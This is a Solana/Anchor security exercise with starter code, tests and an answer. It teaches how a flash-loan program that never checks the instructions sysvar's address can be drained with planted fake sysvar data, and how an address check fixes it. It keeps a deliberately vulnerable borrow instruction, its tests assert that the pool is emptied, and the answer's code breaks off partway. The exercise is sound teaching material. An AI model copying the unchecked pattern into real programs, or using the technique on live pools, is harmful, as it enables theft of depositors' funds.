# Problem 1318: A Fake Instructions Sysvar

- **Difficulty:** Hard
- **Topics:** Anchor, instructions sysvar, instruction introspection, flash loans, sysvar address check, exploit then fix, LiteSVM
- **Source:** Original. Read [`solana-instructions-sysvar`](https://docs.rs/solana-instructions-sysvar/3.0.1/solana_instructions_sysvar/fn.load_instruction_at_checked.html)
  and [Anchor: account constraints (`address`)](https://www.anchor-lang.com/docs/references/account-constraints).

## Real-world context

**From security reviews:** Helius's guide to Solana program security advises that even accounts a
program only reads must be checked, by address or by owner, and names sysvars as the example
([Helius: A Hitchhiker's Guide to Solana Program Security](https://helius.dev/blog/a-hitchhikers-guide-to-solana-program-security)).

A program that reads the other instructions of its transaction (to require a signature
verification before it, or a repayment after it) is trusting the account it reads them from. If it
never checks that this account is the real instructions sysvar, the caller can pass any account
with data of the same shape and write the other instructions themselves. A signature check that
trusted such an account was behind the 2022 Wormhole bridge exploit, and auditors look for the
missing address check in every program that uses instruction introspection.

## Problem

A lending pool offers flash loans of lamports. `Pool { bump }` is a PDA with seeds `[b"pool"]`;
its lamports above its rent-exempt minimum are the funds. The instructions:

- `flash_repay(amount)` (given, correct): the `borrower` signs and pays `amount` lamports to the pool.
- `flash_borrow_legacy(amount)` (given, deployed today, **vulnerable**) and `flash_borrow(amount)` (the
  successor; its code is a copy of the legacy one and you fix it): move `amount` lamports from the pool
  to the signing `borrower`, **provided that the last instruction of the transaction is a
  `flash_repay` of this program that pays the same pool at least `amount + fee(amount)`** (the fee is
  `amount / 100`). The program does not trust the transaction to repay later: it reads the
  transaction's instructions from the `instructions` account, which should be the instructions
  sysvar, and fails with `FlashError::MissingRepay` (6001) when the repayment is not there. The
  given function `check_repay_follows` does this check; it reads the sysvar layout by hand (older
  SDKs had unchecked loader functions that did the same on any account data).

The honest use is one transaction: `[flash_borrow(a), ...whatever the borrower does with the money..., flash_repay(a + fee)]`.
The tests run real transactions in
[LiteSVM](https://docs.rs/litesvm/0.18.4/litesvm/struct.LiteSVM.html) against your compiled program.

**Part 1, exploit.** Write `exploit(target, view, loan)`. It returns an `Attack`: accounts the
attacker creates first (`planted`: an address and the bytes in it; on a real cluster the attacker
would fill an account of their own with a program of their own, the test does it with
`put_account`) and the instructions of one transaction that the attacker signs. The attacker
must end up with `loan` lamports of the pool's money and **never repay**: no `flash_repay` may
be sent. `view.scratch_account` is an address where the attacker can place data. Part 1 runs against
`Target::Legacy`. The helpers `borrow_ix`, `repay_ix`, `fee` and `sysvar_data` (the bytes that the
runtime writes into the real instructions sysvar for a list of instructions) are given.

**Part 2, fix.** Fix `flash_borrow` so that the same exploit sent to `Target::Current` fails with
`FlashError::WrongInstructionsSysvar` (6000), Anchor's `ConstraintAddress` (2012) or
`InstructionError::UnsupportedSysvar` (the error of the SDK's checked loaders), moves no
lamports, and so that an honest flash loan through the real instructions sysvar still works.
`check_repay_follows` is shared with the legacy instruction: do not change it.

## Examples

```text
the pool holds 5_000_000_000 lamports above its rent-exempt minimum

exploit(Legacy, view, loan = 3_000_000_000), signed by the attacker only -> ok
    the attacker gains 3_000_000_000 lamports and never repays
    the pool lost 3_000_000_000; fee(3_000_000_000) = 30_000_000 was never paid

exploit(Current, view, 3_000_000_000) after the fix -> error 6000, 2012 or UnsupportedSysvar
    the pool is unchanged

honest: [flash_borrow(1_000_000_000), flash_repay(1_010_000_000)] with the real sysvar -> ok
    the pool earns 10_000_000 lamports
honest: [flash_borrow(1_000_000_000)] alone                      -> MissingRepay (6001)
```

## Constraints

- Part 1: the attack transaction contains no `flash_repay`, and its only signer (besides the fee
  payer) is the attacker. Do not edit the legacy instruction or the tests.
- Part 2: change `flash_borrow` or its accounts struct only; `FlashError` codes stay as they are.

## Hints

1. `check_repay_follows` reads the *data* of the `instructions` account. What does it know about
   the account's address? What would it take to satisfy the checks on that data?
2. The checks look at the instruction count, the current index (the last two bytes), and the last
   instruction: its program id, its first eight bytes, the amount that follows them and its first
   account. `sysvar_data` builds all of this from a list of `Instruction`s.
3. Fix: compare `instructions.key()` with the instructions sysvar id before reading it
   (`require_keys_eq!` or `#[account(address = ...)]`), or use the SDK's `load_instruction_at_checked`.

## Starter code

Write your code in [`anchor/practice/p1318_instructions_sysvar_spoof/src/lib.rs`](../anchor/practice/p1318_instructions_sysvar_spoof/src/lib.rs) (replace every `todo!(...)`, keep the tests unchanged), then build the program and run its tests:

```bash
cd anchor
cargo build-sbf --manifest-path practice/p1318_instructions_sysvar_spoof/Cargo.toml
cargo test -p p1318_instructions_sysvar_spoof_practice
```

```rust
use anchor_lang::prelude::*;
use anchor_lang::solana_program::instruction::Instruction;
use anchor_lang::{Discriminator, InstructionData, ToAccountMetas};

declare_id!("AiFgTv7gxyMQr8HyPG7R77mUoqcJXQW8w23pPAewmBvu");

pub const POOL_SEED: &[u8] = b"pool";

/// The address of the instructions sysvar.
pub const INSTRUCTIONS_SYSVAR: Pubkey = pubkey!("Sysvar1nstructions1111111111111111111111111");

#[program]
pub mod p1318_instructions_sysvar_spoof {
    use super::*;

    pub fn init_pool(ctx: Context<InitPool>) -> Result<()> {
        ctx.accounts.pool.set_inner(Pool {
            bump: ctx.bumps.pool,
        });
        Ok(())
    }

    /// The deployed version. Vulnerable: do not edit.
    pub fn flash_borrow_legacy(ctx: Context<FlashBorrowLegacy>, amount: u64) -> Result<()> {
        check_repay_follows(
            &ctx.accounts.instructions.to_account_info(),
            &ctx.accounts.pool.key(),
            amount,
        )?;
        lend(&ctx.accounts.pool, &ctx.accounts.borrower, amount)
    }

    /// The successor of `flash_borrow_legacy`: fix it.
    pub fn flash_borrow(ctx: Context<FlashBorrow>, amount: u64) -> Result<()> {
        check_repay_follows(
            &ctx.accounts.instructions.to_account_info(),
            &ctx.accounts.pool.key(),
            amount,
        )?;
        lend(&ctx.accounts.pool, &ctx.accounts.borrower, amount)
    }

    pub fn flash_repay(ctx: Context<FlashRepay>, amount: u64) -> Result<()> {
        anchor_lang::system_program::transfer(
            CpiContext::new(
                ctx.accounts.system_program.key(),
                anchor_lang::system_program::Transfer {
                    from: ctx.accounts.borrower.to_account_info(),
                    to: ctx.accounts.pool.to_account_info(),
                },
            ),
            amount,
        )
    }
}

/// The fee of a flash loan of `amount` lamports: 1 percent, rounded down.
pub fn fee(amount: u64) -> u64 {
    amount / 100
}

/// Moves `amount` lamports from the pool to the borrower, keeping the pool rent-exempt.
fn lend<'info>(pool: &Account<'info, Pool>, borrower: &Signer<'info>, amount: u64) -> Result<()> {
    let pool_info = pool.to_account_info();
    let borrower_info = borrower.to_account_info();
    let minimum = Rent::get()?.minimum_balance(pool_info.data_len());
    let remaining = pool_info
        .lamports()
        .checked_sub(amount)
        .filter(|remaining| *remaining >= minimum)
        .ok_or(FlashError::PoolTooSmall)?;
    let credited = borrower_info
        .lamports()
        .checked_add(amount)
        .ok_or(FlashError::Overflow)?;
    **pool_info.try_borrow_mut_lamports()? = remaining;
    **borrower_info.try_borrow_mut_lamports()? = credited;
    Ok(())
}

/// Requires that a repayment follows in the transaction whose instructions are stored in `instructions`:
/// the transaction must have an instruction after the current one, and its last instruction must be
/// a `flash_repay` of this program whose first account is `pool` and whose amount is at least
/// `amount + fee(amount)`.
///
/// It reads the bytes of `instructions` and does not look at the address of that account.
fn check_repay_follows(instructions: &AccountInfo, pool: &Pubkey, amount: u64) -> Result<()> {
    let data = instructions.try_borrow_data()?;
    let count = read_u16(&data, 0)?;
    let current = read_u16(&data, data.len().saturating_sub(2))?;
    require!(count > current + 1, FlashError::MissingRepay);
    let last = parse_instruction(&data, count - 1)?;
    let required = amount
        .checked_add(fee(amount))
        .ok_or(FlashError::Overflow)?;
    let paid = last
        .data
        .get(8..16)
        .and_then(|bytes| <[u8; 8]>::try_from(bytes).ok())
        .map(u64::from_le_bytes);
    let is_repay = last.program_id == crate::ID
        && last.data.get(..8) == Some(instruction::FlashRepay::DISCRIMINATOR)
        && last.first_account == Some(*pool)
        && paid.is_some_and(|paid| paid >= required);
    require!(is_repay, FlashError::MissingRepay);
    Ok(())
}

struct ParsedInstruction {
    program_id: Pubkey,
    first_account: Option<Pubkey>,
    data: Vec<u8>,
}

fn read_u16(data: &[u8], at: usize) -> Result<usize> {
    data.get(at..at + 2)
        .map(|bytes| usize::from(u16::from_le_bytes([bytes[0], bytes[1]])))
        .ok_or_else(|| error!(FlashError::MalformedSysvar))
}

fn read_pubkey(data: &[u8], at: usize) -> Result<Pubkey> {
    data.get(at..at + 32)
        .and_then(|bytes| <[u8; 32]>::try_from(bytes).ok())
        .map(Pubkey::new_from_array)
        .ok_or_else(|| error!(FlashError::MalformedSysvar))
}

/// Instruction `index` of the sysvar layout: `[u16 count][u16 offset; count]`, then at each offset
/// `[u16 accounts][(u8 flags, 32-byte key); accounts][32-byte program id][u16 length][data]`.
fn parse_instruction(data: &[u8], index: usize) -> Result<ParsedInstruction> {
    let start = read_u16(data, 2 + 2 * index)?;
    let accounts = read_u16(data, start)?;
    let first_account = if accounts > 0 {
        Some(read_pubkey(data, start + 3)?)
    } else {
        None
    };
    let program_at = start + 2 + 33 * accounts;
    let program_id = read_pubkey(data, program_at)?;
    let length = read_u16(data, program_at + 32)?;
    let bytes = data
        .get(program_at + 34..program_at + 34 + length)
        .ok_or_else(|| error!(FlashError::MalformedSysvar))?;
    Ok(ParsedInstruction {
        program_id,
        first_account,
        data: bytes.to_vec(),
    })
}

#[derive(Accounts)]
pub struct InitPool<'info> {
    #[account(init, payer = payer, space = 8 + Pool::INIT_SPACE, seeds = [POOL_SEED], bump)]
    pub pool: Account<'info, Pool>,
    #[account(mut)]
    pub payer: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct FlashBorrowLegacy<'info> {
    #[account(mut, seeds = [POOL_SEED], bump = pool.bump)]
    pub pool: Account<'info, Pool>,
    #[account(mut)]
    pub borrower: Signer<'info>,
    /// CHECK: should be the instructions sysvar. There is no typed Anchor account for it.
    pub instructions: UncheckedAccount<'info>,
}

#[derive(Accounts)]
pub struct FlashBorrow<'info> {
    #[account(mut, seeds = [POOL_SEED], bump = pool.bump)]
    pub pool: Account<'info, Pool>,
    #[account(mut)]
    pub borrower: Signer<'info>,
    /// CHECK: should be the instructions sysvar. There is no typed Anchor account for it.
    pub instructions: UncheckedAccount<'info>,
}

#[derive(Accounts)]
pub struct FlashRepay<'info> {
    #[account(mut, seeds = [POOL_SEED], bump = pool.bump)]
    pub pool: Account<'info, Pool>,
    #[account(mut)]
    pub borrower: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[account]
#[derive(InitSpace)]
pub struct Pool {
    pub bump: u8,
}

#[error_code]
pub enum FlashError {
    #[msg("the instructions account is not the instructions sysvar")]
    WrongInstructionsSysvar,
    #[msg("the transaction does not end with a sufficient flash_repay")]
    MissingRepay,
    #[msg("the instructions account holds malformed data")]
    MalformedSysvar,
    #[msg("the pool cannot lend this much and stay rent-exempt")]
    PoolTooSmall,
    #[msg("arithmetic overflow")]
    Overflow,
}

/// Which borrow instruction a transaction goes to.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Target {
    /// `flash_borrow_legacy`, the deployed version.
    Legacy,
    /// `flash_borrow`, the version you fix.
    Current,
}

/// An account that the attacker creates and fills before the attack transaction.
#[derive(Clone, Debug)]
pub struct PlantedAccount {
    pub address: Pubkey,
    pub data: Vec<u8>,
}

/// An attack: accounts to create first, then the instructions of one transaction.
#[derive(Clone, Debug)]
pub struct Attack {
    pub planted: Vec<PlantedAccount>,
    pub instructions: Vec<Instruction>,
}

/// What an attacker knows before attacking.
#[derive(Clone, Copy, Debug)]
pub struct AttackerView {
    /// The attacker's wallet. It signs the attack transaction.
    pub attacker: Pubkey,
    /// An address where the attacker can place data of their choice.
    pub scratch_account: Pubkey,
}

pub fn pool_address() -> Pubkey {
    Pubkey::find_program_address(&[POOL_SEED], &ID).0
}

pub fn init_pool_ix(payer: Pubkey) -> Instruction {
    Instruction {
        program_id: ID,
        accounts: accounts::InitPool {
            pool: pool_address(),
            payer,
            system_program: anchor_lang::system_program::ID,
        }
        .to_account_metas(None),
        data: instruction::InitPool {}.data(),
    }
}

/// A borrow of `amount` lamports that reads the transaction's instructions from `instructions`.
pub fn borrow_ix(
    target: Target,
    borrower: Pubkey,
    instructions: Pubkey,
    amount: u64,
) -> Instruction {
    let pool = pool_address();
    match target {
        Target::Legacy => Instruction {
            program_id: ID,
            accounts: accounts::FlashBorrowLegacy {
                pool,
                borrower,
                instructions,
            }
            .to_account_metas(None),
            data: instruction::FlashBorrowLegacy { amount }.data(),
        },
        Target::Current => Instruction {
            program_id: ID,
            accounts: accounts::FlashBorrow {
                pool,
                borrower,
                instructions,
            }
            .to_account_metas(None),
            data: instruction::FlashBorrow { amount }.data(),
        },
    }
}

/// A repayment of `amount` lamports (the loan plus its fee).
pub fn repay_ix(borrower: Pubkey, amount: u64) -> Instruction {
    Instruction {
        program_id: ID,
        accounts: accounts::FlashRepay {
            pool: pool_address(),
            borrower,
            system_program: anchor_lang::system_program::ID,
        }
        .to_account_metas(None),
        data: instruction::FlashRepay { amount }.data(),
    }
}

/// The bytes that the runtime writes into the instructions sysvar account for a transaction made of
/// `instructions` (the current index at the end is 0, the first instruction).
#[cfg(not(target_os = "solana"))]
pub fn sysvar_data(instructions: &[Instruction]) -> Vec<u8> {
    use anchor_lang::solana_program::sysvar::instructions::{
        construct_instructions_data, BorrowedAccountMeta, BorrowedInstruction,
    };
    let borrowed: Vec<BorrowedInstruction> = instructions
        .iter()
        .map(|ix| BorrowedInstruction {
            program_id: &ix.program_id,
            accounts: ix
                .accounts
                .iter()
                .map(|meta| BorrowedAccountMeta {
                    pubkey: &meta.pubkey,
                    is_signer: meta.is_signer,
                    is_writable: meta.is_writable,
                })
                .collect(),
            data: &ix.data,
        })
        .collect();
    construct_instructions_data(&borrowed)
}

/// Part 1. The attack that leaves `loan` lamports of the pool with `view.attacker` and sends no
/// `flash_repay`.
#[cfg(not(target_os = "solana"))]
pub fn exploit(target: Target, view: &AttackerView, loan: u64) -> Attack {
    todo!("Write your solution here")
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```rust
#[cfg(test)]
mod tests {
    use super::*;
    use anchor_lang::solana_program::sysvar::SysvarId;
    use test_utils::*;

    const SOL: u64 = 1_000_000_000;

    struct Fixture {
        svm: LiteSVM,
        payer: Keypair,
    }

    /// A pool with `spare` lamports above its rent-exempt minimum.
    fn fixture(spare: u64) -> Fixture {
        let (mut svm, payer) = test_utils::setup!(ID);
        send(&mut svm, &payer, &[init_pool_ix(payer.pubkey())], &[]).expect("init_pool");
        let top_up = anchor_lang::solana_program::system_instruction::transfer(
            &payer.pubkey(),
            &pool_address(),
            spare,
        );
        send(&mut svm, &payer, &[top_up], &[]).expect("fund the pool");
        Fixture { svm, payer }
    }

    fn lamports(f: &Fixture, address: Pubkey) -> u64 {
        f.svm.get_balance(&address).unwrap_or(0)
    }

    fn pool_spare(f: &Fixture) -> u64 {
        let minimum = f
            .svm
            .minimum_balance_for_rent_exemption(8 + Pool::INIT_SPACE);
        lamports(f, pool_address()) - minimum
    }

    fn borrower(f: &mut Fixture) -> Keypair {
        funded_keypair(&mut f.svm, SOL)
    }

    /// Plants the attack's accounts (owned by "a program of the attacker") and sends it.
    fn run_attack(
        f: &mut Fixture,
        target: Target,
        attacker: &Keypair,
        loan: u64,
    ) -> TransactionResult {
        let view = AttackerView {
            attacker: attacker.pubkey(),
            scratch_account: Pubkey::new_unique(),
        };
        let attack = exploit(target, &view, loan);
        let attacker_program = Pubkey::new_unique();
        for planted in &attack.planted {
            put_account(
                &mut f.svm,
                planted.address,
                attacker_program,
                planted.data.clone(),
            );
        }
        let repay = instruction::FlashRepay::DISCRIMINATOR;
        assert!(
            attack
                .instructions
                .iter()
                .all(|ix| ix.program_id != ID || ix.data.get(..8) != Some(repay)),
            "the attack must not repay"
        );
        send(&mut f.svm, &f.payer, &attack.instructions, &[attacker])
    }

    /// `[borrow(real sysvar), repay(amount + fee)]`.
    fn honest_loan(
        f: &mut Fixture,
        target: Target,
        borrower: &Keypair,
        amount: u64,
        repaid: u64,
    ) -> TransactionResult {
        let ixs = [
            borrow_ix(target, borrower.pubkey(), INSTRUCTIONS_SYSVAR, amount),
            repay_ix(borrower.pubkey(), repaid),
        ];
        send(&mut f.svm, &f.payer, &ixs, &[borrower])
    }

    fn rejected_as_spoof(result: &TransactionResult) -> bool {
        let wrong_sysvar = u32::from(FlashError::WrongInstructionsSysvar);
        let constraint_address = anchor_lang::error::ErrorCode::ConstraintAddress as u32;
        match custom_error(result) {
            Some(code) => code == wrong_sysvar || code == constraint_address,
            None => instruction_error(result) == Some(InstructionError::UnsupportedSysvar),
        }
    }

    #[test]
    fn exploit_borrows_without_ever_repaying() {
        let mut f = fixture(5 * SOL);
        let attacker = borrower(&mut f);
        let before = lamports(&f, attacker.pubkey());
        run_attack(&mut f, Target::Legacy, &attacker, 3 * SOL).expect("the exploit succeeds");
        assert_eq!(lamports(&f, attacker.pubkey()), before + 3 * SOL);
        assert_eq!(pool_spare(&f), 2 * SOL);
    }

    #[test]
    fn exploit_can_empty_the_pool() {
        let mut f = fixture(5 * SOL);
        let attacker = borrower(&mut f);
        run_attack(&mut f, Target::Legacy, &attacker, 5 * SOL).expect("the exploit succeeds");
        assert_eq!(pool_spare(&f), 0);
        assert_eq!(lamports(&f, attacker.pubkey()), 6 * SOL);
    }

    #[test]
    fn exploit_satisfies_the_checks_for_any_loan_size() {
        let mut f = fixture(5 * SOL);
        let attacker = borrower(&mut f);
        for loan in [1, 99, 1_234_567_891] {
            let before = lamports(&f, attacker.pubkey());
            run_attack(&mut f, Target::Legacy, &attacker, loan).expect("the exploit succeeds");
            assert_eq!(
                lamports(&f, attacker.pubkey()),
                before + loan,
                "loan {loan}"
            );
        }
    }

    #[test]
    fn current_borrow_rejects_the_fake_instructions_account() {
        let mut f = fixture(5 * SOL);
        let attacker = borrower(&mut f);
        let before = lamports(&f, attacker.pubkey());
        let result = run_attack(&mut f, Target::Current, &attacker, 3 * SOL);
        assert!(
            rejected_as_spoof(&result),
            "expected WrongInstructionsSysvar (6000), ConstraintAddress (2012) or UnsupportedSysvar, got {:?}",
            instruction_error(&result)
        );
        assert_eq!(pool_spare(&f), 5 * SOL);
        assert_eq!(lamports(&f, attacker.pubkey()), before);
    }

    #[test]
    fn current_borrow_still_works_with_the_real_sysvar() {
        let mut f = fixture(5 * SOL);
        let attacker = borrower(&mut f);
        let result = run_attack(&mut f, Target::Current, &attacker, 3 * SOL);
        assert!(
            rejected_as_spoof(&result),
            "the attack must fail first, got {:?}",
            instruction_error(&result)
        );
        let honest = borrower(&mut f);
        let before = lamports(&f, honest.pubkey());
        honest_loan(&mut f, Target::Current, &honest, SOL, SOL + 10_000_000)
            .expect("an honest flash loan");
        assert_eq!(lamports(&f, honest.pubkey()), before - 10_000_000);
        assert_eq!(
            pool_spare(&f),
            5 * SOL + 10_000_000,
            "the pool earned the fee"
        );
    }

    #[test]
    fn current_borrow_still_demands_a_sufficient_repayment() {
        let mut f = fixture(5 * SOL);
        let attacker = borrower(&mut f);
        let result = run_attack(&mut f, Target::Current, &attacker, SOL);
        assert!(
            rejected_as_spoof(&result),
            "the attack must fail first, got {:?}",
            instruction_error(&result)
        );
        let honest = borrower(&mut f);
        let alone = borrow_ix(Target::Current, honest.pubkey(), INSTRUCTIONS_SYSVAR, SOL);
        let result = send(&mut f.svm, &f.payer, &[alone], &[&honest]);
        assert_eq!(
            custom_error(&result),
            Some(u32::from(FlashError::MissingRepay)),
            "no repayment in the transaction"
        );
        let result = honest_loan(&mut f, Target::Current, &honest, SOL, SOL + 9_999_999);
        assert_eq!(
            custom_error(&result),
            Some(u32::from(FlashError::MissingRepay)),
            "one lamport short of the fee"
        );
        assert_eq!(pool_spare(&f), 5 * SOL);
    }

    #[test]
    fn current_borrow_rejects_other_real_sysvars_too() {
        let mut f = fixture(5 * SOL);
        let attacker = borrower(&mut f);
        let result = run_attack(&mut f, Target::Current, &attacker, SOL);
        assert!(
            rejected_as_spoof(&result),
            "the attack must fail first, got {:?}",
            instruction_error(&result)
        );
        // The clock sysvar is a real sysvar, but not the one that holds the instructions.
        let clock = Clock::id();
        let honest = borrower(&mut f);
        let ixs = [
            borrow_ix(Target::Current, honest.pubkey(), clock, SOL),
            repay_ix(honest.pubkey(), SOL + 10_000_000),
        ];
        let result = send(&mut f.svm, &f.payer, &ixs, &[&honest]);
        assert!(
            rejected_as_spoof(&result),
            "the clock sysvar must be rejected, got {:?}",
            instruction_error(&result)
        );
        assert_eq!(pool_spare(&f), 5 * SOL);
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** The data of the sysvar is only trustworthy because the runtime writes it. `check_repay_follows`
parses whatever account it is handed, so an account that the attacker filled with the bytes of
a transaction `[flash_borrow, flash_repay(loan + fee)]` convinces it that a repayment follows, while
the real transaction contains only the borrow. The exploit builds those two instructions, serializes
them with `sysvar_data`, plants the bytes at the scratch address and passes that address as the
`instructions` account. Nothing in the program compares it with the sysvar id, and the real
transaction never repays.

The fix is an address check: `require_keys_eq!(instructions.key(), INSTRUCTIONS_SYSVAR, ..)` in the
handler (or `address = INSTRUCTIONS_SYSVAR` on the account), or the checked loaders of the SDK
(`load_instruction_at_checked`, `load_current_index_checked`), which return `UnsupportedSysvar`.
With the check, the only account that passes is the real sysvar, which the runtime fills with the
real instructions of the transaction.

**Rust concepts:** parsing a binary layout from a byte slice with `slice::get` and
`u16::from_le_bytes`, `Option` and `Result` chaining with `ok_or`, `#[cfg(not(target_os = "solana"))]` for
client-side helpers, `Instruction` and `ToAccountMetas`.

```rust
use anchor_lang::prelude::*;
use anchor_lang::solana_program::instruction::Instruction;
use anchor_lang::{Discriminator, InstructionData, ToAccountMetas};

declare_id!("AiFgTv7gxyMQr8HyPG7R77mUoqcJXQW8w23pPAewmBvu");

pub const POOL_SEED: &[u8] = b"pool";

/// The address of the instructions sysvar.
pub const INSTRUCTIONS_SYSVAR: Pubkey = pubkey!("Sysvar1nstructions1111111111111111111111111");

#[program]
pub mod p1318_instructions_sysvar_spoof {
    use super::*;

    pub fn init_pool(ctx: Context<InitPool>) -> Result<()> {
        ctx.accounts.pool.set_inner(Pool {
            bump: ctx.bumps.pool,
        });
        Ok(())
    }

    /// The deployed version. Vulnerable: do not edit.
    pub fn flash_borrow_legacy(ctx: Context<FlashBorrowLegacy>, amount: u64) -> Result<()> {
        check_repay_follows(
            &ctx.accounts.instructions.to_account_info(),
            &ctx.accounts.pool.key(),
            amount,
        )?;
        lend(&ctx.accounts.pool, &ctx.accounts.borrower, amount)
    }

    /// The successor of `flash_borrow_legacy`: fix it.
    pub fn flash_borrow(ctx: Context<FlashBorrow>, amount: u64) -> Result<()> {
        require_keys_eq!(
            ctx.accounts.instructions.key(),
            INSTRUCTIONS_SYSVAR,
            FlashError::WrongInstructionsSysvar
        );
        check_repay_follows(
            &ctx.accounts.instructions.to_account_info(),
            &ctx.accounts.pool.key(),
            amount,
        )?;
        lend(&ctx.accounts.pool, &ctx.accounts.borrower, amount)
    }

    pub fn flash_repay(ctx: Context<FlashRepay>, amount: u64) -> Result<()> {
        anchor_lang::system_program::transfer(
            CpiContext::new(
                ctx.accounts.system_program.key(),
                anchor_lang::system_program::Transfer {
                    from: ctx.accounts.borrower.to_account_info(),
                    to: ctx.accounts.pool.to_account_info(),
                },
            ),
            amount,
        )
    }
}

/// The fee of a flash loan of `amount` lamports: 1 percent, rounded down.
pub fn fee(amount: u64) -> u64 {
    amount / 100
}

/// Moves `amount` lamports from the pool to the borrower, keeping the pool rent-exempt.
fn lend<'info>(pool: &Account<'info, Pool>, borrower: &Signer<'info>, amount: u64) -> Result<()> {
    let pool_info = pool.to_account_info();
    let borrower_info = borrower.to_account_info();
    let minimum = Rent::get()?.minimum_balance(pool_info.data_len());
    let remaining = pool_info
        .lamports()
        .checked_sub(amount)
        .filter(|remaining| *remaining >= minimum)
        .ok_or(FlashError::PoolTooSmall)?;
    let credited = borrower_info
        .lamports()
        .checked_add(amount)
        .ok_or(FlashError::Overflow)?;
    **pool_info.try_borrow_mut_lamports()? = remaining;
    **borrower_info.try_borrow_mut_lamports()? = credited;
    Ok(())
}

/// Requires that a repayment follows in the transaction whose instructions are stored in `instructions`:
/// the transaction must have an instruction after the current one, and its last instruction must be
/// a `flash_repay` of this program whose first account is `pool` and whose amount is at least
/// `amount + fee(amount)`.
///
/// It reads the bytes of `instructions` and does not look at the address of that account.
fn check_repay_follows(instructions: &AccountInfo, pool: &Pubkey, amount: u64) -> Result<()> {
    let data = instructions.try_borrow_data()?;
    let count = read_u16(&data, 0)?;
    let current = read_u16(&data, data.len().saturating_sub(2))?;
    require!(count > current + 1, FlashError::MissingRepay);
    let last = parse_instruction(&data, count - 1)?;
    let required = amount
        .checked_add(fee(amount))
        .ok_or(FlashError::Overflow)?;
    let paid = last
        .data
        .get(8..16)
        .and_then(|bytes| <[u8; 8]>::try_from(bytes).ok())
        .map(u64::from_le_bytes);
    let is_repay = last.program_id == crate::ID
        && last.data.get(..8) == Some(instruction::FlashRepay::DISCRIMINATOR)
        && last.first_account == Some(*pool)
        && paid.is_some_and(|paid| paid >= required);
    require!(is_repay, FlashError::MissingRepay);
    Ok(())
}

struct ParsedInstruction {
    program_id: Pubkey,
    first_account: Option<Pubkey>,
    data: Vec<u8>,
}

fn read_u16(data: &[u8], at: usize) -> Result<usize> {
    data.get(at..at + 2)
        .map(|bytes| usize::from(u16::from_le_bytes([bytes[0], bytes[1]])))
        .ok_or_else(|| error!(FlashError::MalformedSysvar))
}

fn read_pubkey(data: &[u8], at: usize) -> Result<Pubkey> {
    data.get(at..at + 32)
        .and_then(|bytes| <[u8; 32]>::try_from(bytes).ok())
        .map(Pubkey::new_from_array)
        .ok_or_else(|| error!(FlashError::MalformedSysvar))
}

/// Instruction `index` of the sysvar layout: `[u16 count][u16 offset; count]`, then at each offset
/// `[u16 accounts][(u8 flags, 32-byte key); accounts][32-byte program id][u16 length][data]`.
fn parse_instruction(data: &[u8], index: usize) -> Result<ParsedInstruction> {
    let start = read_u16(data, 2 + 2 * index)?;
    let accounts = read_u16(data, start)?;
    let first_account = if accounts > 0 {
        Some(read_pubkey(data, start + 3)?)
    } else {
        None
    };
    let program_at = start + 2 + 33 * accounts;
    let program_id = read_pubkey(data, program_at)?;
    let length = read_u16(data, program_at + 32)?;
    let bytes = data
        .get(program_at + 34..program_at + 34 + length)
        .ok_or_else(|| error!(FlashError::MalformedSysvar))?;
    Ok(ParsedInstruction {
        program_id,
        first_account,
        data: bytes.to_vec(),
    })
}

#[derive(Accounts)]
pub struct InitPool<'info> {
    #[account(init, payer = payer, space = 8 + Pool::INIT_SPACE, seeds = [POOL_SEED], bump)]
    pub pool: Account<'info, Pool>,
    #[account(mut)]
    pub payer: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct FlashBorrowLegacy<'info> {
    #[account(mut, seeds = [POOL_SEED], bump = pool.bump)]
    pub pool: Account<'info, Pool>,
    #[account(mut)]
    pub borrower: Signer<'info>,
    /// CHECK: should be the instructions sysvar. There is no typed Anchor account for it.
    pub instructions: UncheckedAccount<'info>,
}

#[derive(Accounts)]
pub struct FlashBorrow<'info> {
    #[account(mut, seeds = [POOL_SEED], bump = pool.bump)]
    pub pool: Account<'info, Pool>,
    #[account(mut)]
    pub borrower: Signer<'info>,
    /// CHECK: should be the instructions sysvar. There is no typed Anchor account for it.
    pub instructions: UncheckedAccount<'info>,
}

#[derive(Accounts)]
pub struct FlashRepay<'info> {
    #[account(mut, seeds = [POOL_SEED], bump = pool.bump)]
    pub pool: Account<'info, Pool>,
    #[account(mut)]
    pub borrower: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[account]
#[derive(InitSpace)]
pub struct Pool {
    pub bump: u8,
}

#[error_code]
pub enum FlashError {
    #[msg("the instructions account is not the instructions sysvar")]
    WrongInstructionsSysvar,
    #[msg("the transaction does not end with a sufficient flash_repay")]
    MissingRepay,
    #[msg("the instructions account holds malformed data")]
    MalformedSysvar,
    #[msg("the pool cannot lend this much and stay rent-exempt")]
    PoolTooSmall,
    #[msg("arithmetic overflow")]
    Overflow,
}

/// Which borrow instruction a transaction goes to.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Target {
    /// `flash_borrow_legacy`, the deployed version.
    Legacy,
    /// `flash_borrow`, the version you fix.
    Current,
}

/// An account that the attacker creates and fills before the attack transaction.
#[derive(Clone, Debug)]
pub struct PlantedAccount {
    pub address: Pubkey,
    pub data: Vec<u8>,
}

/// An attack: accounts to create first, then the instructions of one transaction.
#[derive(Clone, Debug)]
pub struct Attack {
    pub planted: Vec<PlantedAccount>,
    pub instructions: Vec<Instruction>,
}

/// What an attacker knows before attacking.
#[derive(Clone, Copy, Debug)]
pub struct AttackerView {
    /// The attacker's wallet. It signs the attack transaction.
    pub attacker: Pubkey,
    /// An address where the attacker can place data of their choice.
    pub scratch_account: Pubkey,
}

pub fn pool_address() -> Pubkey {
    Pubkey::find_program_address(&[POOL_SEED], &ID).0
}

pub fn init_pool_ix(payer: Pubkey) -> Instruction {
    Instruction {
        program_id: ID,
        accounts: accounts::InitPool {
            pool: pool_address(),
            payer,
            system_program: anchor_lang::system_program::ID,
        }
        .to_account_metas(None),
        data: instruction::InitPool {}.data(),
    }
}

/// A borrow of `amount` lamports that reads the transaction's instructions from `instructions`.
pub fn borrow_ix(
    target: Target,
    borrower: Pubkey,
    instructions: Pubkey,
    amount: u64,
) -> Instruction {
    let pool = pool_address();
    match target {
        Target::Legacy => Instruction {
            program_id: ID,
